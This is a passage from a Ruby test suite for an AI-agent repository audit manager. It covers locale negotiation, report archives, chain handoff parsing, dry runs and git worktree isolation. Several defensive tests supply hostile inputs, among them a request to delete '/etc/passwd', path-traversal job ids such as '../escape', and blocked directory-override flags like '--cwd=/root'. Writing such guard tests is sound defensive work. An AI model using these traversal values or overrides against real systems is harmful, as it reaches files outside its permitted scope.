    assert_equal "en", detect.call("tr;q=0,en;q=1")
    assert_equal "tr", detect.call("en;q=0.2,tr;q=0.9")
    assert_equal "en", detect.call("de,tr;q=0.5,en;q=0.8")
    assert_equal "tr", detect.call("tr-TR;q=0.7,en-US;q=0.3")

    # A missing q defaults to 1.0, which outranks an explicit lower weight.
    assert_equal "en", detect.call("tr;q=0.9,en")

    # Malformed and out-of-range q values are treated as unacceptable.
    assert_equal "en", detect.call("tr;q=abc,en;q=1")
    assert_equal "en", detect.call("tr;q=1.5,en;q=0.5")
    assert_nil detect.call("fr;q=0")
    assert_nil detect.call("en;q=0,tr;q=0")
    assert_equal "en", detect.call("en")
  end

  def test_dashboard_honors_accept_language_quality_values
    get "/", {}, { "HTTP_ACCEPT_LANGUAGE" => "tr;q=0,en;q=1" }
    assert_equal 200, last_response.status
    assert_includes last_response.body, '<html lang="en"'
    assert_includes last_response.body, "Multi-Repo Job Dashboard"

    get "/", {}, { "HTTP_ACCEPT_LANGUAGE" => "en;q=0.2,tr;q=0.9" }
    assert_equal 200, last_response.status
    assert_includes last_response.body, '<html lang="tr"'
    assert_includes last_response.body, "Çoklu Repo İş Paneli"
  end

  def test_i18n_reload_survives_yaml_alias_in_locale
    alias_yml = <<~YAML
      ui:
        dashboard:
          heading: &heading "Alias Heading"
          title: *heading
    YAML
    with_temp_locales("en" => alias_yml, "tr" => alias_yml) do
      assert_equal "Alias Heading", AuditManager::I18n.t("ui.dashboard.heading", locale: "en")
      assert_equal "Alias Heading", AuditManager::I18n.t("ui.dashboard.title", locale: "en")
      assert_equal "Alias Heading", AuditManager::I18n.t("ui.dashboard.heading", locale: "tr")
    end
  end

  def test_i18n_reload_degrades_single_malformed_locale_to_english_fallback
    good_yml = <<~YAML
      ui:
        dashboard:
          heading: "Good Heading"
    YAML
    with_temp_locales("en" => good_yml, "tr" => "ui: [unclosed\n") do
      # The broken Turkish file must not take down the English locale.
      assert_equal "Good Heading", AuditManager::I18n.t("ui.dashboard.heading", locale: "en")
      # Turkish degrades to {} and falls back to the English value.
      assert_equal "Good Heading", AuditManager::I18n.t("ui.dashboard.heading", locale: "tr")
    end
  end

  def test_en_and_tr_locales_have_identical_keys_and_placeholders
    AuditManager::I18n.reload!
    en = AuditManager::I18n.translations["en"]
    tr = AuditManager::I18n.translations["tr"]

    flatten = lambda do |hash, prefix = ""|
      hash.each_with_object({}) do |(key, value), out|
        full = prefix.empty? ? key.to_s : "#{prefix}.#{key}"
        if value.is_a?(Hash)
          out.merge!(flatten.call(value, full))
        else
          out[full] = value.to_s
        end
      end
    end
    en_flat = flatten.call(en)
    tr_flat = flatten.call(tr)

    assert_equal en_flat.keys.sort, tr_flat.keys.sort, "en/tr locale key sets diverged"

    placeholders = ->(text) { text.scan(/%\{(\w+)\}/).flatten.sort }
    (en_flat.keys & tr_flat.keys).each do |key|
      assert_equal placeholders.call(en_flat[key]), placeholders.call(tr_flat[key]),
                   "placeholder names/arity diverged for #{key}"
    end
  end

  def test_ui_reports_archive_download_delete_and_traversal_guard
    create_sample_job("sample-local-audit")
    ENV["AUDIT_DRY_RUN"] = "1"
    runner = AuditManager::Runner.new(config: @config)
    result = runner.run_job("sample-local-audit")
    report_file = result["report_file"]
    assert File.file?(report_file)

    err_file = report_file.sub(/\.md\z/, ".err.log")
    File.write(err_file, "sample stderr warning\n")

    # Archive listing (no file param)
    get "/reports"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, "Report Archive"
    assert_includes last_response.body, File.basename(report_file)
    assert_includes last_response.body, "Latest"

    # Filter by job_id and search query
    get "/reports?job_id=sample-local-audit&q=sample-local"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, File.basename(report_file)

    get "/reports?q=nonexistent-needle-xyz"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, "No reports match these filters"

    # Download endpoint
    get "/reports?file=#{URI.encode_www_form_component(report_file)}&download=1"
    assert_predicate last_response, :ok?
    assert_includes last_response.headers["Content-Disposition"].to_s, "attachment"
    assert_includes last_response.headers["Content-Disposition"].to_s, File.basename(report_file)

    # Path traversal blocked on delete
    post "/reports/delete", { "file" => "/etc/passwd" }
    assert_equal 403, last_response.status

    # Delete allowed report (also cleans up .err.log and broken latest symlink)
    post "/reports/delete", { "file" => report_file }
    assert_equal 302, last_response.status
    refute_path_exists report_file
    refute_path_exists err_file
  end

  def test_post_jobs_ignores_caller_report_dir_and_reports_cannot_escape_configured_roots
    external = File.join(@tmp_dir, "external-reports")
    FileUtils.mkdir_p(external)
    secret = File.join(external, "secret.md")
    File.write(secret, "# External secret\n")

    post "/jobs", {
      "id" => "external-report-job",
      "name" => "External Report Job",
      "repo_dir" => @repo_dir,
      "source_type" => "prompt",
      "agent_type" => "agy",
      "audit_prompt" => "Check",
      "timeout_sec" => "60",
      "report_dir" => external
    }
    assert_equal 302, last_response.status
    job = AuditManager::JobStore.new(@config).find("external-report-job")
    assert_equal File.expand_path(@config.reports_dir), job["report_dir"]

    # The edit path must strip it too.
    post "/jobs/external-report-job", {
      "id" => "external-report-job",
      "name" => "External Report Job Updated",
      "repo_dir" => @repo_dir,
      "source_type" => "prompt",
      "agent_type" => "agy",
      "audit_prompt" => "Check",
      "timeout_sec" => "60",
      "report_dir" => external
    }
    assert_equal 302, last_response.status
    job = AuditManager::JobStore.new(@config).find("external-report-job")
    assert_equal "External Report Job Updated", job["name"]
    assert_equal File.expand_path(@config.reports_dir), job["report_dir"]

    # A job that does store an external report_dir (e.g. created via CLI)
    # must not widen the web report-access allowlist either.
    AuditManager::JobStore.new(@config).save({
                                               "id" => "cli-external-report",
                                               "name" => "CLI External Report",
                                               "repo_dir" => @repo_dir,
                                               "source_type" => "prompt",
                                               "agent_type" => "agy",
                                               "audit_prompt" => "Check",
                                               "timeout_sec" => "60",
                                               "report_dir" => external
                                             })

    get "/reports", { "file" => secret, "view" => "raw" }
    assert_equal 403, last_response.status

    post "/reports/delete", { "file" => secret }
    assert_equal 403, last_response.status
    assert_path_exists secret
  end

  def test_ui_system_page_clone_job_pagination_and_localized_errors
    # System / Doctor & Agents page
    get "/system"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, "System Diagnostics &amp; Agents"
    assert_includes last_response.body, AuditManager::VERSION
    assert_includes last_response.body, RUBY_VERSION
    assert_includes last_response.body, "claude"
    assert_includes last_response.body, "codex"
    assert_includes last_response.body, "codex exec -s read-only"
    assert_includes last_response.body, "opencode run"
    assert_includes last_response.body, 'href="/jobs/new?agent_type=custom"'
    if AuditManager::AgentRegistry.all_with_status.any? { |a| !a["installed"] && a["id"] != "custom" }
      assert_includes last_response.body, 'disabled aria-disabled="true"'
    end

    # Clone job form prefill
    create_sample_job("sample-local-audit")
    get "/jobs/new?clone_from=sample-local-audit"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, "(Copy)"

    # Agent preselection from System page
    get "/jobs/new?agent_type=claude"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, 'value="claude" selected'

    # Dashboard Dry-Run All, Duplicate, and pagination controls
    get "/?per_page=25&page=1"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, "Dry-Run All"
    assert_includes last_response.body, "Duplicate"

    # Localized 404 errors (EN default vs TR)
    get "/jobs/does-not-exist/edit"
    assert_equal 404, last_response.status
    assert_equal "Job not found.", last_response.body

    get "/jobs/does-not-exist/edit?lang=tr"
    assert_equal 404, last_response.status
    assert_equal "İş bulunamadı.", last_response.body
  end

  def test_chain_handoff_extraction_and_normalization
    md = <<~MD
      # Audit Findings
      Found 2 issues.

      ```json klim-handoff
      {
        "continue": true,
        "severity": "high",
        "summary": "Two issues found",
        "next_focus": ["Check auth.rb"],
        "data": { "count": 2 }
      }
      ```
    MD
    res = AuditManager::ChainHandoff.extract(md)
    assert res[:found]
    assert res[:valid]
    assert_equal true, res[:data]["continue"]
    assert_equal "high", res[:data]["severity"]
    assert_equal "Two issues found", res[:data]["summary"]
    assert_equal ["Check auth.rb"], res[:data]["next_focus"]
    assert_equal({ "count" => 2 }, res[:data]["data"])

    broken = "```json klim-handoff\n{not json}\n```"
    bad = AuditManager::ChainHandoff.extract(broken)
    assert bad[:found]
    refute bad[:valid]
    assert_includes bad[:error], "Invalid JSON"

    missing = "# Just markdown without handoff"
    none = AuditManager::ChainHandoff.extract(missing)
    refute none[:found]
    refute none[:valid]
  end

  def test_chain_handoff_tolerates_single_layer_escaped_quotes
    escaped = <<~'MD'
      ```json klim-handoff
      {\"continue\": true, \"severity\": \"low\", \"summary\": \"ok\", \"data\": {\"dry_run\": false}}
      ```
    MD
    res = AuditManager::ChainHandoff.extract(escaped)
    assert res[:found]
    assert res[:valid], res[:error]
    assert_equal true, res[:data]["continue"]
    assert_equal "low", res[:data]["severity"]
    assert_equal "ok", res[:data]["summary"]
    assert_equal({ "dry_run" => false }, res[:data]["data"])

    malformed = <<~'MD'
      ```json klim-handoff
      {\"continue\": true,}
      ```
    MD
    bad = AuditManager::ChainHandoff.extract(malformed)
    assert bad[:found]
    refute bad[:valid]
    assert_includes bad[:error], "Invalid JSON"

    contract = AuditManager::ChainHandoff.build_output_instructions(step_index: 1, total_steps: 2)
    assert_includes contract, "raw, unescaped JSON"
  end

  def test_chain_handoff_preserves_backslash_escapes_in_double_encoded_envelope
    escaped = <<~'MD'
      ```json klim-handoff
      {\"continue\": false, \"severity\": \"info\", \"summary\": \"Line one\\nLine two\", \"data\": {\"path\": \"C:\\\\Users\\\\test\"}}
      ```
    MD
    res = AuditManager::ChainHandoff.extract(escaped)
    assert res[:found]
    assert res[:valid], res[:error]
    assert_equal false, res[:data]["continue"]
    assert_equal "Line one\nLine two", res[:data]["summary"]
    assert_equal "C:\\Users\\test", res[:data]["data"]["path"]

    raw_newlines = <<~'MD'
      ```json klim-handoff
      {\"continue\": true,
       \"severity\": \"low\",
       \"summary\": \"ok\"}
      ```
    MD
    fallback = AuditManager::ChainHandoff.extract(raw_newlines)
    assert fallback[:found]
    assert fallback[:valid], fallback[:error]
    assert_equal "ok", fallback[:data]["summary"]
  end

  def test_strict_chain_accepts_single_layer_escaped_handoff
    job_store = AuditManager::JobStore.new(@config)
    chain_store = AuditManager::ChainStore.new(@config)
    escaped_script = <<~'SH'
      #!/usr/bin/env bash
      echo '# Escaped Handoff'
      echo '```json klim-handoff'
      echo '{\"continue\": false, \"severity\": \"info\", \"summary\": \"Escaped ok\"}'
      echo '```'
    SH
    job_store.save(
      { "id" => "escaped-handoff-job", "name" => "Escaped Handoff", "repo_dir" => @repo_dir,
        "source_type" => "inline", "timeout_sec" => 30, "enabled" => false },
      inline_script: escaped_script,
      creating: true
    )
    chain_store.save(
      { "id" => "escaped-strict-chain", "name" => "Escaped Strict", "steps" => %w[escaped-handoff-job],
        "handoff_mode" => "strict", "enabled" => false },
      creating: true
    )

    manifest = AuditManager::ChainRunner.new(config: @config).run_chain("escaped-strict-chain")
    assert_equal "ok", manifest["status"]
    assert_equal "ok", manifest["steps"][0]["status"]
    assert_equal "Escaped ok", manifest["steps"][0]["handoff"]["summary"]
  end

  def test_chain_runner_handoff_passing_early_stop_and_strict_mode
    job_store = AuditManager::JobStore.new(@config)
    chain_store = AuditManager::ChainStore.new(@config)
    chain_runner = AuditManager::ChainRunner.new(config: @config)

    # Step 1 emits markdown + klim-handoff JSON
    step1_script = <<~SH
      #!/usr/bin/env bash
      set -euo pipefail
      echo "# Step 1 Audit"
      echo '```json klim-handoff'
      echo '{"continue": true, "severity": "high", "summary": "Found issue X", "next_focus": ["Verify X"], "data": {"findings": 1}}'
      echo '```'
    SH
    job_store.save(
      { "id" => "chain-step-1", "name" => "Step 1", "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 30, "enabled" => false },
      inline_script: step1_script,
      creating: true
    )

    # Step 2 reads KLIM_CHAIN_INPUT_FILE and echoes prev_handoff summary
    step2_script = <<~SH
      #!/usr/bin/env bash
      set -euo pipefail
      echo "# Step 2 Verification"
      echo "INPUT_FILE=${KLIM_CHAIN_INPUT_FILE}"
      echo "PREV_JOB=${KLIM_PREV_JOB_ID}"
      grep -q "Found issue X" "${KLIM_CHAIN_INPUT_FILE}"
      echo '```json klim-handoff'
      echo '{"continue": false, "severity": "info", "summary": "Verified issue X", "next_focus": [], "data": {"verified": true}}'
      echo '```'
    SH
    job_store.save(
      { "id" => "chain-step-2", "name" => "Step 2", "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 30, "enabled" => false },
      inline_script: step2_script,
      creating: true
    )

    chain_store.save(
      {
        "id" => "two-step-audit",
        "name" => "Two Step Audit",
        "steps" => %w[chain-step-1 chain-step-2],
        "cron_expr" => "0 3 * * *",
        "handoff_mode" => "strict",
        "stop_on_error" => true,
        "enabled" => true
      },
      creating: true
    )

    manifest = chain_runner.run_chain("two-step-audit")
    assert_equal "ok", manifest["status"]
    assert_equal 2, manifest["steps"].size
    assert_equal "ok", manifest["steps"][0]["status"]
    assert_equal "ok", manifest["steps"][1]["status"]
    assert_equal "Found issue X", manifest["steps"][0]["handoff"]["summary"]
    assert_equal "Verified issue X", manifest["steps"][1]["handoff"]["summary"]
    assert File.file?(manifest["steps"][1]["input_file"])
    assert File.file?(manifest["steps"][1]["handoff_file"])

    input2 = JSON.parse(File.read(manifest["steps"][1]["input_file"]))
    assert_equal "chain-step-1", input2["prev_job_id"]
    assert_equal "Found issue X", input2["prev_handoff"]["summary"]

    latest = chain_store.latest_run("two-step-audit")
    assert_equal manifest["chain_run_id"], latest["chain_run_id"]

    # History entries carry chain metadata
    history = AuditManager::HistoryStore.new(@config).all(limit: 5)
    assert(history.any? { |r| r["chain_id"] == "two-step-audit" && r["step_index"] == 2 })

    # Early stop via continue: false
    early_stop_script = <<~SH
      #!/usr/bin/env bash
      echo "# Clean repo"
      echo '```json klim-handoff'
      echo '{"continue": false, "severity": "info", "summary": "Nothing to review"}'
      echo '```'
    SH
    job_store.save(
      { "id" => "chain-early", "name" => "Early Stop", "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 30, "enabled" => false },
      inline_script: early_stop_script,
      creating: true
    )
    chain_store.save(
      { "id" => "early-chain", "name" => "Early Chain", "steps" => %w[chain-early chain-step-2], "enabled" => false },
      creating: true
    )
    early_manifest = chain_runner.run_chain("early-chain")
    assert_equal "ok", early_manifest["status"]
    assert_equal "stopped_by_handoff", early_manifest["stop_reason"]
    assert_equal "skipped_by_handoff", early_manifest["steps"][1]["status"]

    # Strict mode fails if handoff block is missing
    no_handoff_script = "#!/usr/bin/env bash\necho '# Plain markdown only'\n"
    job_store.save(
      { "id" => "chain-plain", "name" => "Plain", "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 30, "enabled" => false },
      inline_script: no_handoff_script,
      creating: true
    )
    chain_store.save(
      { "id" => "strict-chain", "name" => "Strict", "steps" => %w[chain-plain chain-step-2], "handoff_mode" => "strict", "enabled" => false },
      creating: true
    )
    strict_manifest = chain_runner.run_chain("strict-chain")
    assert_equal "error", strict_manifest["status"]
    assert_equal "invalid_handoff", strict_manifest["stop_reason"]
    assert_equal "invalid_output", strict_manifest["steps"][0]["status"]
    assert_equal "skipped", strict_manifest["steps"][1]["status"]

    # Scheduler includes enabled chain with cron_expr across Linux, macOS, Windows
    linux_sched = AuditManager::Scheduler.new(@config, os: :linux)
    assert_includes linux_sched.preview[:stdout], "'chains' 'run' 'two-step-audit'"

    mac_sched = AuditManager::Scheduler.new(@config, os: :macos)
    assert_includes mac_sched.preview[:stdout], "io.klim.chain.two-step-audit"

    win_sched = AuditManager::Scheduler.new(@config, os: :windows)
    assert_includes win_sched.preview[:stdout], "\\Klim\\klim-chain-two-step-audit"
  end

  def test_cli_and_ui_chains_workflow
    create_sample_job("sample-local-audit")

    code, out, err = run_cli([
                               "chains", "create",
                               "--id", "cli-chain",
                               "--name", "CLI Chain",
                               "--steps", "sample-local-audit,sample-local-audit",
                               "--cron", "30 4 * * *",
                               "--json"
                             ])
    assert_equal 0, code, err
    created = JSON.parse(out)
    assert_equal "cli-chain", created["id"]
    assert_equal 2, created["steps"].size

    code, out, err = run_cli(["chains", "run", "cli-chain", "--dry-run", "--json"])
    assert_equal 0, code, err
    manifest = JSON.parse(out)
    assert_equal "ok", manifest["status"]
    assert_equal 2, manifest["steps"].size
    assert manifest["steps"][0]["handoff_valid"]

    code, out, err = run_cli(["chains", "runs", "cli-chain", "--json"])
    assert_equal 0, code, err
    runs = JSON.parse(out)
    assert_equal 1, runs.size

    # UI routes
    get "/chains"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, "CLI Chain"

    get "/chains/new"
    assert_predicate last_response, :ok?

    get "/chains/cli-chain/edit"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, "CLI Chain"

    get "/chains/cli-chain/runs"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, manifest["chain_run_id"]
    assert_includes last_response.body, "klim-handoff"

    post "/chains/cli-chain/toggle"
    assert_equal 302, last_response.status

    post "/chains/cli-chain/delete"
    assert_equal 302, last_response.status
    assert_nil AuditManager::ChainStore.new(@config).find("cli-chain")

    # AI Chain Draft API (dry-run + suggested_new_jobs + POST /api/jobs + validation)
    ENV["AUDIT_DRY_RUN"] = "1"
    post "/api/chains/draft", JSON.generate({ "intent" => "Nightly 03:00 strict security audit then 2nd opinion review", "agent_type" => "agy" }), { "CONTENT_TYPE" => "application/json" }
    assert_predicate last_response, :ok?
    draft_res = JSON.parse(last_response.body)
    assert draft_res["ok"]
    assert_equal "0 3 * * *", draft_res.dig("draft", "cron_expr")
    assert_equal "strict", draft_res.dig("draft", "handoff_mode")
    assert_equal ["sample-local-audit"], draft_res.dig("draft", "steps")
    assert_equal %w[sample-local-audit second-opinion-review], draft_res.dig("draft", "planned_steps")
    assert_equal 1, draft_res["suggested_new_jobs"].size

    # Approve and create suggested jobs via POST /api/jobs (idempotent on repeat)
    post "/api/jobs", JSON.generate({ "jobs" => draft_res["suggested_new_jobs"] }), { "CONTENT_TYPE" => "application/json" }
    assert_equal 201, last_response.status
    batch_res = JSON.parse(last_response.body)
    assert batch_res["ok"]
    assert_equal(["second-opinion-review"], batch_res["created"].map { |j| j["id"] })
    refute_nil AuditManager::JobStore.new(@config).find("second-opinion-review")

    post "/api/jobs", JSON.generate({ "jobs" => draft_res["suggested_new_jobs"] }), { "CONTENT_TYPE" => "application/json" }
    assert_equal 201, last_response.status
    repeat_res = JSON.parse(last_response.body)
    assert_equal ["second-opinion-review"], repeat_res["skipped_existing"]

    post "/api/chains/draft", JSON.generate({ "intent" => "", "agent_type" => "agy" }), { "CONTENT_TYPE" => "application/json" }
    assert_equal 422, last_response.status

    # ResourceDrafter APIs (jobs, prompts, scripts) + UI forms & report follow-up links
    post "/api/jobs/draft", JSON.generate({ "intent" => "Monday 09:00 Ruby dependency audit", "agent_type" => "agy" }), { "CONTENT_TYPE" => "application/json" }
    assert_predicate last_response, :ok?
    job_draft = JSON.parse(last_response.body)
    assert job_draft["ok"]
    assert_equal "0 9 * * 1", job_draft.dig("draft", "cron_expr")

    post "/api/prompts/draft", JSON.generate({ "intent" => "Check auth guards and SQL injection", "agent_type" => "agy" }), { "CONTENT_TYPE" => "application/json" }
    assert_predicate last_response, :ok?
    prompt_draft = JSON.parse(last_response.body)
    assert prompt_draft["ok"]
    assert_includes prompt_draft.dig("draft", "content"), "READ-ONLY"

    post "/api/scripts/draft", JSON.generate({ "intent" => "Print git branch and summary", "agent_type" => "agy" }), { "CONTENT_TYPE" => "application/json" }
    assert_predicate last_response, :ok?
    script_draft = JSON.parse(last_response.body)
    assert script_draft["ok"]
    assert script_draft.dig("syntax", "ok")
    expected_guard = AuditManager::Platform.windows? ? '$ErrorActionPreference = "Stop"' : "set -euo pipefail"
    assert_includes script_draft.dig("draft", "content"), expected_guard

    get "/jobs/new?intent=Check+security"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, "klim-job-draft"
    assert_includes last_response.body, "Check security"

    get "/prompts/new"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, "klim-prompt-draft"

    get "/scripts/new"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, "klim-script-draft"
  end

  def test_dry_run_skips_side_effecting_custom_scripts_in_run_and_chains
    marker = File.join(@tmp_dir, "script-ran")
    script_path = File.join(@tmp_dir, "side-effect.sh")
    File.write(script_path, "#!/usr/bin/env bash\nset -euo pipefail\ntouch '#{marker}'\n")
    File.chmod(0o755, script_path)

    store = AuditManager::JobStore.new(@config)
    store.save({ "id" => "dry-run-file-job", "name" => "Dry Run File", "enabled" => true,
                 "repo_dir" => @repo_dir, "source_type" => "file", "script_path" => script_path,
                 "timeout_sec" => 30 }, creating: true)
    store.save({ "id" => "dry-run-inline-job", "name" => "Dry Run Inline", "enabled" => true,
                 "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 30 },
               inline_script: "#!/usr/bin/env bash\ntouch '#{marker}'\n", creating: true)
    AuditManager::ChainStore.new(@config).save(
      { "id" => "dry-run-chain", "name" => "Dry Run Chain",
        "steps" => %w[dry-run-file-job dry-run-inline-job], "handoff_mode" => "strict", "enabled" => true },
      creating: true
    )

    code, out, err = run_cli(["run", "dry-run-file-job", "--dry-run", "--json"])
    assert_equal 0, code, err
    rec = JSON.parse(out)
    assert_equal "ok", rec["status"]
    assert_includes File.read(rec["report_file"]), "Dry-Run Report"
    refute_path_exists marker

    code, out, err = run_cli(["run", "dry-run-inline-job", "--dry-run", "--json"])
    assert_equal 0, code, err
    assert_equal "ok", JSON.parse(out)["status"]
    refute_path_exists marker

    code, out, err = run_cli(["chains", "run", "dry-run-chain", "--dry-run", "--json"])
    assert_equal 0, code, err
    manifest = JSON.parse(out)
    assert_equal "ok", manifest["status"]
    assert_equal 2, manifest["steps"].size
    manifest["steps"].each do |step|
      assert_equal "ok", step["status"]
      assert_equal true, step["handoff_valid"]
      assert_equal true, step["handoff"]["data"]["dry_run"]
    end
    refute_path_exists marker
  end

  def test_dry_run_file_job_missing_script_fails_before_synthetic_report
    marker = File.join(@tmp_dir, "missing-script-marked")
    missing_script = File.join(@tmp_dir, "does-not-exist.sh")
    AuditManager::JobStore.new(@config).save(
      { "id" => "dry-run-missing-script", "name" => "Dry Run Missing Script", "enabled" => true,
        "repo_dir" => @repo_dir, "source_type" => "file", "script_path" => missing_script,
        "timeout_sec" => 30 },
      creating: true
    )

    code, out, err = run_cli(["run", "dry-run-missing-script", "--dry-run", "--json"])
    assert_equal 1, code, err
    rec = JSON.parse(out)
    assert_equal "error", rec["status"]
    assert_equal 127, rec["exit_code"]
    assert_includes File.read(rec["report_file"]), "script_path does not exist"
    refute_path_exists marker
  end

  def test_worktree_write_isolation_local_commit_and_cleanup
    # Codex sandbox flag switches based on workspace_mode
    ro_cmd = AuditManager::AgentRegistry.build_command(agent_type: "codex", agent_bin: "codex", prompt: "hi", workspace_mode: "read_only")
    ww_cmd = AuditManager::AgentRegistry.build_command(agent_type: "codex", agent_bin: "codex", prompt: "hi", workspace_mode: "worktree_write")
    assert_equal %w[codex exec -s read-only -- hi], ro_cmd
    assert_equal %w[codex exec -s workspace-write -- hi], ww_cmd

    job_store = AuditManager::JobStore.new(@config)
    runner = AuditManager::Runner.new(config: @config)

    # 1) Job that writes a file inside isolated worktree
    writer_script = <<~SH
      #!/usr/bin/env bash
      set -euo pipefail
      echo "# Fix Applied"
      echo "WORKTREE_MODE=${AUDIT_WORKSPACE_MODE}"
      echo "fixed line" > fixed_by_agent.txt
    SH
    job_store.save(
      {
        "id" => "wt-fix-job",
        "name" => "Worktree Fix Job",
        "repo_dir" => @repo_dir,
        "workspace_mode" => "worktree_write",
        "source_type" => "inline",
        "timeout_sec" => 30,
        "enabled" => false
      },
      inline_script: writer_script,
      creating: true
    )

    rec = runner.run_job("wt-fix-job")
    assert_equal "ok", rec["status"]
    assert_equal "worktree_write", rec["workspace_mode"]
    assert rec["worktree_branch"].to_s.start_with?("klim/wt-fix-job/")
    assert_equal 1, rec["changed_files_count"]

    # Main repo working tree must remain 100% untouched!
    refute_path_exists File.join(@repo_dir, "fixed_by_agent.txt")
    main_status, = Open3.capture3("git", "status", "--porcelain", chdir: @repo_dir)
    assert_equal "", main_status.strip

    # Isolated branch must exist and contain the committed file
    branch_files, _, st = Open3.capture3("git", "ls-tree", "-r", "--name-only", rec["worktree_branch"], chdir: @repo_dir)
    assert_predicate st, :success?
    assert_includes branch_files, "fixed_by_agent.txt"

    # Temporary worktree directory must be cleaned up
    assert_equal [], Dir.children(@config.worktrees_dir)

    # Report must contain Worktree Summary + diff stat
    report_body = File.read(rec["report_file"])
    assert_includes report_body, "## Worktree Summary"
    assert_includes report_body, rec["worktree_branch"]
    assert_includes report_body, "fixed_by_agent.txt"

    # 2) No-change run cleans up both worktree AND empty branch
    noop_script = "#!/usr/bin/env bash\necho '# No changes needed'\n"
    job_store.save(
      {
        "id" => "wt-noop-job",
        "name" => "Worktree Noop Job",
        "repo_dir" => @repo_dir,
        "workspace_mode" => "worktree_write",
        "source_type" => "inline",
        "timeout_sec" => 30,
        "enabled" => false
      },
      inline_script: noop_script,
      creating: true
    )

    noop_rec = runner.run_job("wt-noop-job")
    assert_equal "ok", noop_rec["status"]
    assert_nil noop_rec["worktree_branch"]
    branches_out, = Open3.capture3("git", "branch", "--list", "klim/wt-noop-job/*", chdir: @repo_dir)
    assert_equal "", branches_out.strip

    # 3) Chain: Step 1 (worktree_write) -> Step 2 (worktree_write) continues from Step 1's branch
    step2_wt_script = <<~SH
      #!/usr/bin/env bash
      set -euo pipefail
      test -f fixed_by_agent.txt
      test -n "${KLIM_PREV_WORKTREE_BRANCH}"
      echo "step 2 addition" > step2_followup.txt
      echo "# Step 2 Built On Step 1 (${KLIM_PREV_WORKTREE_BRANCH})"
    SH
    job_store.save(
      {
        "id" => "wt-step2-job",
        "name" => "Worktree Step 2",
        "repo_dir" => @repo_dir,
        "workspace_mode" => "worktree_write",
        "source_type" => "inline",
        "timeout_sec" => 30,
        "enabled" => false
      },
      inline_script: step2_wt_script,
      creating: true
    )
    AuditManager::ChainStore.new(@config).save(
      {
        "id" => "wt-chain",
        "name" => "Worktree Chain",
        "steps" => %w[wt-fix-job wt-step2-job],
        "enabled" => false
      },
      creating: true
    )
    wt_manifest = AuditManager::ChainRunner.new(config: @config).run_chain("wt-chain")
    assert_equal "ok", wt_manifest["status"]
    step1_branch = wt_manifest["steps"][0]["worktree_branch"]
    step2_branch = wt_manifest["steps"][1]["worktree_branch"]
    refute_nil step1_branch
    refute_nil step2_branch
    step2_files, _, st2 = Open3.capture3("git", "ls-tree", "-r", "--name-only", step2_branch, chdir: @repo_dir)
    assert_predicate st2, :success?
    assert_includes step2_files, "fixed_by_agent.txt"
    assert_includes step2_files, "step2_followup.txt"
    refute_path_exists File.join(@repo_dir, "step2_followup.txt")

    # 4) ResourceDrafter auto-detects worktree_write for fix/implement intent
    ENV["AUDIT_DRY_RUN"] = "1"
    drafter = AuditManager::ResourceDrafter.new(config: @config)
    draft = drafter.draft_job(intent: "Kod review yap ve bulguları düzelt", agent_type: "agy")
    assert_equal "worktree_write", draft.dig("draft", "workspace_mode")
  end

  def test_security_confinement_for_worktree_chain_and_agent_drafter
    wm = AuditManager::WorktreeManager.new(@config)

    # 1) WorktreeManager rejects a subdirectory of a Git repo (prevents parent-repo escape)
    sub_dir = File.join(@repo_dir, "nested-sub")
    FileUtils.mkdir_p(sub_dir)
    err = assert_raises(AuditManager::ValidationError) do
      wm.with_isolated_worktree(repo_dir: sub_dir, job_id: "safe-job", timestamp_tag: "20261214-200000") { |_wt| nil }
    end
    assert_includes err.message, "not the Git repository root"

    # 2) WorktreeManager rejects traversal job_id and invalid timestamp_tag
    assert_raises(AuditManager::ValidationError) do
      wm.with_isolated_worktree(repo_dir: @repo_dir, job_id: "../escape", timestamp_tag: "20261214-200000") { |_wt| nil }
    end
    assert_raises(AuditManager::ValidationError) do
      wm.with_isolated_worktree(repo_dir: @repo_dir, job_id: "safe-job", timestamp_tag: "../bad") { |_wt| nil }
    end

    # 3) ChainRunner rejects tampered chains.json with traversal job_id before mkdir_p
    tampered = [{ "id" => "bad-chain", "name" => "Bad", "enabled" => true, "steps" => ["../../escape"], "handoff_mode" => "best_effort", "stop_on_error" => true }]
    File.write(@config.chains_file, JSON.pretty_generate(tampered))
    assert_raises(AuditManager::ValidationError) do
      AuditManager::ChainRunner.new(config: @config).run_chain("bad-chain")
    end
    refute Dir.exist?(File.join(@config.chains_dir, "escape"))

    # 4) AgentDrafter blocks directory-override CLI flags
    drafter = AuditManager::AgentDrafter.new(config: @config)
    %w[--dir=/etc -C\ /tmp --cwd=/root --add-dir\ /etc].each do |bad_args|
      assert_raises(AuditManager::ValidationError) do
        drafter.request_json(prompt: "hi", agent_type: "agy", agent_args: bad_args)
      end
    end
  end

  def test_chain_runner_handles_deleted_step_job_gracefully
    job_store = AuditManager::JobStore.new(@config)
    chain_store = AuditManager::ChainStore.new(@config)

    ok_script = <<~SH
      #!/usr/bin/env bash
      set -euo pipefail
      echo "# Step 2 OK"
    SH

    job_store.save({
                     "id" => "step-del",
                     "name" => "To Be Deleted",
                     "enabled" => true,
                     "repo_dir" => @repo_dir,
                     "source_type" => "inline",
                     "timeout_sec" => 15
                   }, inline_script: ok_script, creating: true)

    job_store.save({
                     "id" => "step-keep",
                     "name" => "Keep Running",
                     "enabled" => true,
                     "repo_dir" => @repo_dir,
                     "source_type" => "inline",
                     "timeout_sec" => 15
                   }, inline_script: ok_script, creating: true)

    chain_store.save({
                       "id" => "resilient-chain",
                       "name" => "Resilient Chain",
                       "enabled" => true,
                       "steps" => ["step-del", "step-keep"],
                       "handoff_mode" => "best_effort",
                       "stop_on_error" => false
                     }, creating: true)
